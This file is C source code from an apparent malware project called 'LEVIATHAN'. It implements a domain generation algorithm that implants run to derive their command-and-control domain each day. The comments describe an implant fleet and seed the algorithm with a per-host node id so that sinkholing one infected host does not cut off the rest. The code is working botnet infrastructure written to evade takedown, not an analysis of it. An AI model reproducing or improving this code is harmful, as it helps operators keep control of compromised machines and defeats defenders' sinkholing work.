/*
 * LEVIATHAN — DOMAIN GENERATION ALGORITHM (CANONICAL)
 *
 * This is the single source of truth for lv_dga_generate. The previous
 * codebase had two conflicting implementations (net_main.c:17-51 using
 * FILETIME + ".nym/.i2p/.loki/.veilid/.gnunet" TLDs, and dga.c:2 using
 * time() + ".com/.net/...".onion" TLDs) which produced different domains
 * on the same day and collided at link time. We keep the FILETIME
 * version because leviathan.h is Win32 throughout and the TLD set
 * matches the deployed overlay transports rather than public DNS.
 *
 * Determinism: same (day, node_id) -> same domain. Operator side runs
 * the same algorithm against their private seed to recover the C2 FQDN.
 */

#include "../include/leviathan.h"
#include "transport.h"

extern const char *const lv_dga_tlds[];
extern const u32         lv_dga_tld_count;

void lv_dga_generate(char *domain, u32 max_len)
{
    FILETIME ft;
    ULARGE_INTEGER ul;
    u64  now_secs;
    u32  day, month;
    u8   seed[32];
    u8   hash[SHA3_512_BYTES];
    static const char charset[] = "abcdefghijklmnopqrstuvwxyz0123456789";
    u32  len, pos = 0, tld_idx, i;

    GetSystemTimeAsFileTime(&ft);
    ul.LowPart  = ft.dwLowDateTime;
    ul.HighPart = ft.dwHighDateTime;
    /* 100-ns intervals since 1601 -> Unix seconds since 1970 */
    now_secs = (ul.QuadPart - 116444736000000000ULL) / 10000000ULL;
    day    = (u32)(now_secs / 86400);
    month  = (u32)(now_secs / (86400 * 30));

    /* Seed material: secret constant + day + month + per-node id.
     * Adding node_id lets every implant on a different host emit a
     * disjoint C2 candidate set so a sinkhole for one host doesn't
     * close the whole fleet. */
    memset(seed, 0, sizeof(seed));
    *(u64 *)(seed + 0)  = LV_DGA_SEED;
    *(u32 *)(seed + 8)  = day;
    *(u32 *)(seed + 12) = month;
    *(u32 *)(seed + 16) = g_state.node_id;

    sha3_512(seed, 20, hash);

    len = 8 + (hash[0] % 9);            /* 8-16 char label */
    for (i = 0; i < len && pos < max_len - 8; i++)
        domain[pos++] = charset[hash[i + 1] % 36];

    tld_idx = (day / 7 + hash[16]) % lv_dga_tld_count;
    {
        const char *tld = lv_dga_tlds[tld_idx];
        for (i = 0; tld[i] && pos < max_len - 1; i++)
            domain[pos++] = tld[i];
    }
    domain[pos] = 0;
}
